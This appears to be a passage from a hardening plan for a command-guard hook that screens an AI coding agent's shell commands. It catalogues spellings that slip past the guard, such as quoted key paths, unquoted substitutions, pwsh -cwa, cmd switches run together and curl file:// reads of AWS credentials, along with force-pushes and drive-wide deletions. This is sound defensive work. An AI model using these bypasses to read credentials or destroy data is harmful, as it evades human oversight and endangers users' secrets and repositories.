  only those holding a heredoc were. Check: `(trap '' XFSZ; ulimit -f 0; read -r v <<<x && echo "check is void"; printf '%s' '{"hook_event_name":"PreToolUse","tool_name":"PowerShell","tool_input":{"command":"git push --force origin main"}}' | bash scripts/command-guard.sh 2>&1; echo "exit $?") | cat`,
  run from a `BASH_COMPAT=5.0 bash` — exit 0 means open, unless it says the check is void.
  **Disposition:** fixed on 2026-12-22 (**DD-175**); the same check now gives exit 2.
- **F4 — a quote inside a file's name (2026-12-24; the spill-guard plan's F9): fixed by G15, 2026-12-26 (**DD-224**); `cat id\_rsa` still passes.** A quote inside the name in an input
  redirection hides a secret file from the read rail. Measured with `--command`: `cat ~/'.netrc'` and
  `tr a b < "d"/id_rsa` are refused, and `tr a b < ~/'.netrc'`, `tr a b < "$HOME"/".netrc"` and
  `tr a b < d/"id_rsa"` exit 0, before S1e and after it. Of the same class, an escaped blank in a home
  directory's name hides its `.npmrc`, as an operand too: `cat '/home/a b/.npmrc'` is refused and
  `cat /home/a\ b/.npmrc` exits 0. Quoting part of a path is ordinary. A backslash inside the file's
  own name (`cat id\_rsa`) also passes and is evasion, not a mistake, as the script's header says of
  `r\m`. It is none of the four fork kinds: the change is reversible, `split_words` is the precedent,
  the version would be a PATCH like S1e's, and no process changes.
- **F5 — an unquoted substitution (2026-12-24; the spill-guard plan's F10): fixed by G16, 2026-12-26 (**DD-216**).** An unquoted substitution hides the words
  after it. Measured with `--command`: `git -C "$(pwd)" push --force origin main` is refused, and
  `git -C $(pwd) push --force origin main`, the same with backticks, `cat $(true) ~/.netrc` and
  `git > >(tee log) push --force origin main` exit 0, before S6e and after it. The first is an ordinary
  command, and the script's header names only the substitution inside double quotes. It is none of the
  four fork kinds: the change is reversible, bash's own grammar is the spec, the version would be a PATCH
  like S6e's, and no process changes. The cc-safety-net plan's N6b met the same miss (2026-12-25): with the role
  name from an unquoted `$(cat role)` or from backticks, `curl` of the metadata service's `security-credentials/`
  path exits 0, because the word ends before the name; in double quotes it is refused.
- **F6 — a redirection glued to an operand in PowerShell (2026-12-24; found by the spill-guard plan's unit S6f), a proposed unit.** A
  redirection glued to the hook's name hides it from the hook-file advisory in the PowerShell scan,
  as it did in bash before S6f. Measured with `--powershell`: `Remove-Item .git/hooks/pre-push` is
  stopped once, and `Remove-Item .git/hooks/pre-push>$null` and `Remove-Item x >.git/hooks/pre-push`
  exit 0, before S6f and after it; with a blank in front of the operator and behind it both are
  stopped. Check: `scripts/command-guard.sh --powershell 'Remove-Item .git/hooks/pre-push>$null'`,
  exit 0 means open. **Disposition:** fixed on 2026-12-26 by G18a (**DD-220**); the same check now gives exit 2. It was none of the four fork
  kinds: the change is reversible, **DD-188** is the precedent, the version would be a PATCH like
  S6f's, and no process changes.
- **F7 — PowerShell shapes that pass (2026-12-25; found by G1), units G18a and G18b.** The PowerShell rows of §3.13: a glued or
  leading redirection, closed on 2026-12-26 by G18a (**DD-220**), and an empty here-string, a colon-glued path, a shortened option and `\*`, closed the same day by G18b (**DD-221**). Check:
  `scripts/command-guard.sh --command 'pwsh -Exec Bypass -Command "Remove-Item -Recurse C:\"'` — exit 0 means open; it now gives exit 2. It was none of the
  four fork kinds: the change is reversible, PowerShell's own grammar is the spec, the version would be a PATCH
  like S6f's, and no process changes.
- **F8 — `cmd.exe` shapes that pass, and a false refusal in bash (2026-12-25; found by G1), unit G19.** The `cmd` rows and
  the last row of §3.13. Check: `scripts/command-guard.sh --command 'cmd /c "rd,/s,/q,C:\"'` — exit 0 means open. It was
  none of the four fork kinds, for the reasons F7 gives. **Disposition:** fixed on 2026-12-26 by G19 (**DD-222**); the same check now
  gives exit 2. The other rails behind `cmd /c` stay a miss the guard's header names.
- **F9 — a git option with a separate value hides the verb (2026-12-25; found by the cc-safety-net plan's unit
  N2), unit G20.** The deletion rail steps over the value of `-c`, `-C`, `--git-dir` and `--work-tree` only,
  and reads the value of `--config-env`, `--namespace` and `--attr-source` as the subcommand, so the permanent denial
  is missed too, in machine mode as well. The walk that serves the push, `core.hooksPath` and `git credential` rails
  knows the first two and not the third. Measured with `--command` at `a54c620`: `git -c a.b=c clean -fd` is stopped once;
  `git --config-env a.b=X clean -fd`, `git --namespace x clean -fd`, `git --attr-source HEAD clean -fd` and
  `git --attr-source HEAD push --force origin main` exit 0, as do `git -C ~ --namespace x clean -fd`,
  `git --attr-source HEAD config core.hooksPath /tmp` and `git --attr-source HEAD credential fill`, each refused
  without the option. Git 2.43.0 ran `clean -fdn` behind each of the three.
  Check: `scripts/command-guard.sh --command 'git --attr-source HEAD push --force origin main'` — exit 0 means open.
  It is none of the four fork kinds: the change is reversible, the push rail's option list is the precedent (it also holds `--super-prefix`, which git 2.43.0 no longer takes), the
  version would be a PATCH like S6e's, and no process changes. **Disposition:** fixed on 2026-12-26 by G20 (**DD-217**);
  the same check now gives exit 2.
- **F10 — a private key or `.env` behind a backslashed Windows path (2026-12-25; found by the cc-safety-net plan's unit
  N3): fixed by G21, 2026-12-26 (**DD-226**).** `names_credential_store` turns `\` into `/` before it compares, and `names_private_key_file` and
  `names_env_file` do not, so no program on the list is refused there. Measured with `--powershell` on the guard as it was
  before N3: `cat C:\Users\dev\.netrc` is refused, `cat C:\Users\dev\.ssh\id_rsa` exits 0, and `cat C:\Users\dev\.env`
  exits 0 once its one-time advisory is spent. N3 changed neither function. It is the ordinary spelling of a path on
  Windows. Check: `scripts/command-guard.sh --powershell 'cat C:\Users\dev\.ssh\id_rsa'` — exit 0 means open.
  It is none of the four fork kinds: the change is reversible, `names_credential_store` is the precedent, the version
  would be a PATCH, and no process changes.
- **F11 — `git prune` passes (2026-12-25; found by the cc-safety-net plan's unit N9b), unit G22.** With no `--expire` it
  deletes every unreachable object at once, as `git gc --prune=now` does, which N9b gives a one-time advisory (**DD-208**).
  Measured in a scratch repository with git 2.43.0: both deleted the same staged and then dropped object. Of the 558 commands
  N9b kept, 11 are a `git prune` with that effect, most of them git's own tests. `-n` and an older `--expire` must pass.
  Check: `scripts/command-guard.sh --command 'git prune'` — exit 0 means open. It is none of the four fork kinds: the
  change is reversible, the `gc` arm is the precedent, the version would be a MINOR like N9b's, and no process changes.
- **F12 — a credential directory read or archived whole (2026-12-25; found by the cc-safety-net plan's unit N2), parked.** `tar czf out.tgz ~/.ssh`, `cp -r ~/.ssh /tmp/x`,
  `grep -r x ~/.aws`, and an archiver on a listed file (`tar czf out.tgz ~/.ssh/id_rsa`) are ALLOW. The rail lists
  files, for **DD-052**'s precision, and a directory rule would refuse ordinary work that nobody has measured. It
  reopens when a session reads or archives such a directory or file this way. An archiver would go beside `cp`, whose
  destination is not judged, and not in the reader list. Two checks, since one half can close alone:
  `scripts/command-guard.sh --command 'tar czf out.tgz ~/.ssh'` and the same with `~/.ssh/id_rsa` — exit 0 means open.
  It is none of the four fork kinds: nothing is built, and a later unit would bring its own choice.
- **F13 — backup names of a credential file (2026-12-25; found by the cc-safety-net plan's unit N2), parked.** `cat id_rsa.bak` is ALLOW, as the guard's header says, and
  `cat .env.bak` is DENY. The table holds such names only as bare strings, so it is no evidence of use. An exact list
  of eight endings matched none of 16 benign names. It reopens when a session is seen reading or printing such a
  copy, or when the endings are measured against the file names of real repositories. It is none of the four fork kinds:
  nothing is built. Check: `scripts/command-guard.sh --command 'cat id_rsa.bak'` — exit 0 means open.
- **F14 — `curl` reads a listed file through a `file://` URL (2026-12-25; found by the cc-safety-net plan's unit N3), parked.** `curl file:///root/.aws/credentials` prints the
  file and is ALLOW, before N3 and after it. It is a read, not a file sent off the machine, so it is outside N3's scope; the
  guard's header names it. It reopens when a session is seen reading a listed file that way, or when a unit reads
  curl's URL operands for another reason, as N6b does, and can judge this one at no extra cost. N6b tried it
  and took it out (2026-12-25): its review showed a widening of its own, whose refusal can show a token that stood in the
  address. So only the first condition still stands. It is none of the four
  fork kinds: nothing is built. Check: `scripts/command-guard.sh --command 'curl file:///root/.aws/credentials'` — exit 0
  means open.
- **F15 — an advisory's record does not say which git option a directory came from (2026-12-25; found by the cc-safety-net plan's unit N2a), parked.** The record holds a command's
  operands sorted, git's directory values among them, so rerunning one spelling clears another aimed at a different tree:
  `git -C x reset --hard` clears `git --git-dir=x reset --hard`, which discards the current directory's tree, and
  `git -C x -C y …` clears `git -C y -C x …`. `git -C "$X" reset --hard` cleared `git reset --hard "$X"` before N2a too. It
  reopens when a session is seen running two such spellings on one name, or when a unit changes that record for
  another reason. It is none of the four fork kinds: nothing is built. Check, in a scratch directory `d`, each command run once:
  `DESTRUCTIVE_ADVISORY_STATE=d/s scripts/command-guard.sh --command 'git -C x reset --hard'`, then the same with
  `git --git-dir=x reset --hard` — exit 0 from the second means open.
- **F16 — a backslash-newline at the very end hides the last word (2026-12-26; found by G17), unit G23.** Every rail reads the
  command through `$(strip_heredocs …)`, which drops the newline that ends the text, so the backslash in front stays in the
  last word. The hook has dropped it before that, in `extract_command` and `run_hook`, so a fix in `strip_heredocs` alone would miss it. Measured with `check_command`, before G17 and after it: with a backslash-newline behind it, `env `, `export -p `,
  `printenv`, `git push origin main`, `git push origin x --force`, `cat ~/.netrc` and `git credential fill` are allowed, and
  each is refused without it. Bash ran the `printenv`. With a blank in front of the backslash, `printenv ` and
  `git push --force origin main ` are refused. Check: `scripts/command-guard.sh --command $'env \\\n'` — exit 0 means open.
  It is none of the four fork kinds: the change is reversible, bash's own grammar is the spec, the version would be a PATCH,
  and no process changes.
- **F17 — `-CommandWithArgs` hides its command (2026-12-26; found by G18b), unit G24.** pwsh 7.4 runs the word behind
  `-CommandWithArgs`, or `-cwa`, as a command, and `powershell_wrapper_deletion` does not know the option, so it takes that word for a
  script file. Measured with `--machine --command`, before G18b and after it: `pwsh -cwa "Remove-Item -Recurse C:\"` and the long
  spelling exit 0, and `-c` in their place exits 2. Check:
  `scripts/command-guard.sh --command 'pwsh -cwa "Remove-Item -Recurse C:\"'` — exit 0 means open. It is none of the four fork kinds:
  the change is reversible, pwsh's own parser is the spec, the version would be a PATCH, and no process changes.
- **F18 — a home directory behind a leading `/` in PowerShell (2026-12-26; found by G18b's review), unit G24.** On Windows PowerShell
  reads `/Users/bob` as it reads `\Users\bob`, and only the second is judged at the current drive's root. Measured with `--powershell`, each sent twice:
  `Remove-Item -Recurse /Users/bob`, `… /users` and `… /\*` get the one-time advisory, before G18b and after it, and `… \Users\bob` is
  denied for good since G18b. Check: `scripts/command-guard.sh --machine --powershell 'Remove-Item -Recurse /Users/bob'` — exit 0 means
  open. It is none of the four fork kinds: the change is reversible, PowerShell's path rule is the spec, the version would be a PATCH,
  and no process changes.
- **F19 — `cmd` switches run together, and `/r` (2026-12-26; found by G19), unit G25.** `cmd /d/c "rd /s /q C:\\"`, `cmd /s/c …` and
  `cmd /r …` exit 0, before G19 and after it, and `cmd /d /c …` exits 2. That `cmd.exe` takes switches run together, and `/r` for `/c`, is what
  is known of it and was not checked. Check: `scripts/command-guard.sh --command 'cmd /d/c "rd /s /q C:\\"'` — exit 0 means open.
  It is none of the four fork kinds: the change is reversible, `cmd.exe`'s own help is the spec, the version would be a PATCH, and no process changes.
- **F20 — `*.*` in a `cmd.exe` deletion (2026-12-26; found by G19), unit G25.** `cmd /c "del /s /q C:\*.*"` gets the one-time advisory, before
  G19 and after it, and `C:\*` is denied for good. To `cmd.exe` `*.*` matches a name with no dot too, which is what is known of it and was not checked. Check:
  `scripts/command-guard.sh --machine --command 'cmd /c "del /s /q C:\*.*"'` — exit 0 means open. It is none of the four fork kinds, for the reasons F19 gives.
- **F21 — a quoted path with a blank, inside a quoted `cmd` line, is refused for good (2026-12-26; found by G19), unit G25.**
  `cmd /c 'rd /s /q "C:\Users\John Smith\proj"'` is denied for good as a home directory, before G19 and after it, and the same path as a word of its own
  gets the one-time advisory, as both do from PowerShell. `split_words` drops every quote before the arm reads the text. Since G19 a `,`, `;` or `=`
  in such a path does the same; as a word of its own, `"C:\Users,x\proj"` is rightly split, since `cmd.exe` gets it unquoted. Check: `scripts/command-guard.sh --machine --command 'cmd /c '\''rd /s /q "C:\Users\John Smith\proj"'\'` —
  exit 2 means open. It is none of the four fork kinds: the change is reversible, `cmd.exe`'s quoting is the spec, the version would be a PATCH, and no process changes.
- **F22 — seven more spellings the forge rail does not read (2026-12-27; found by G5a), unit G26.** Each exits 0, before G5a and after it, and the plain
  spelling exits 2: `curl -X DELETE` on `HTTPS://api.github.com/repos/o/r`, on the same URL with no scheme, with `:443`, or with a user in front of the host;
  `curl -sX DELETE https://api.github.com/repos/o/r`; `curl --json '{"tag_name":"v1"}' https://api.github.com/repos/o/r/releases`; and
  `gh api -iX DELETE repos/o/r`.
  Check: `scripts/command-guard.sh --command 'curl -sX DELETE https://api.github.com/repos/o/r'` — exit 0 means open. It is none of the four fork kinds: the change
  is reversible, curl's and gh's own option rules are the spec, the version would be a PATCH, and no process changes.

## 9. G1's review of rev 1 and how rev 2 answers it

The reviewer was Gemini 4 Neon at `-e high`, on 2026-12-25 at `28fef29`, in one call over both plans. Its rows on the
cc-safety-net plan are in that plan's §8.1. "Replayed" and "read" are the session's. A remedy's effect is a
prediction until its unit builds it.

| Finding | Re-checked | Outcome in rev 2 |
|---|---|---|
| R3 (P1): G3 contradicts **DD-106** | Read: the row, and the queue, which holds no such item | Rewrite: G3, §1 |
| R4 (P1): the parser reads four hosts now | Read: `extract_command` | Rewrite: §3.2 |
| R6 (P2): finished plans, and a wrong pointer | Read: **DD-193**, **DD-194**; Session discipline is in the protocols file | Rewrite: the opening, §1, §2 item 4 |
| R17 (P1): §3.9's false reason is G16's | Read: the splitter ends a segment at `$(` | Rewrite: G11, after G16 |
| R18 (P2): G5's cause and size | Read: `forge_operation_class` | Split: G5a, G5b |
| R19 (P1): G16's remedy would leave a miss | Replayed: the command is ALLOW today. Read: `split_words` breaks at blanks | Rewrite: G16 |
| R20 (P1): G8 refuses ordinary names | Replayed: `$TEST_PASS`, `$FILE_PAT` and `$MAX_TOKENS` are ALLOW today | Rewrite: G8 |
| R21 (P1): G7 would cry wolf | Replayed: `jq -r '.key'` and a commit message naming `.env` are ADV | Rewrite: G7 |
| R22 (P1): G9's size, and the subshell | Replayed: `(cd ~ && ls) && rm -rf *` is ADV. Read: the splitter breaks at `(` and `)` | Split: G9a, G9b |
| R23 (P2): G3's fork is a widening | Read: the third design rule, **DD-113** | Rewrite: G3 |
| R24 (P2): G2's edge cases | Read: `prepush_is_ancestor` | Rewrite: G2 |
| R25 (P2): G10's size and its key reader | Read: the machine adapter's `Edit` rule | Split: G10a, G10b |
| R26 (P2): G12 mixes free and costly readers | Read: §3.10 | Split: G12a, G12b |
| R27 (P2): `bash -x deploy.sh` | Read: **DB-027** | Rewrite: G14 |
| R28 (P2): G15 and Windows paths | Read: `names_credential_store` | Rewrite: G15 |
| R29 (P3): G6's option (a) | Read: G6 | Rewrite: G6 |
| R31 (P2): the order | Follows from the rows here | Rewrite: §4 |
| R32 (P1): scope F1 | Replayed: both quote forms are ALLOW | Add: G17 |
| R33 (P1): scope F2 | Replayed: exit 0, no answer | Rewrite: inside G3, in two cases |
| R34 (P1): scope F6 | Replayed: §3.13 | Add: G18 |
| R35 (P1): a heredoc that is not one | **Not as reported:** its two examples of a bypass are refused, because the body waits for the word `true}` and not `true`. With a line `true}` the bypass is real (replayed), but nobody writes one by accident. The false refusal of valid bash holds | Add, at a lower priority: G19 |
| R36 (P1): four misses in the `cmd.exe` arm | Replayed: all but `cmd /c "rd /s /q,C:\"`, which is DENY | Add: G19; the other rails behind `cmd /c` are a named miss |
| R37 (P1): six misses in the PowerShell arm | Replayed: all but `git push 2>&1 --force origin main`, which is DENY | Add: G18 |

R30 (P2), the links between the plans, is answered in both: §4's G12a and G12b here, §1.1 and N4a there.
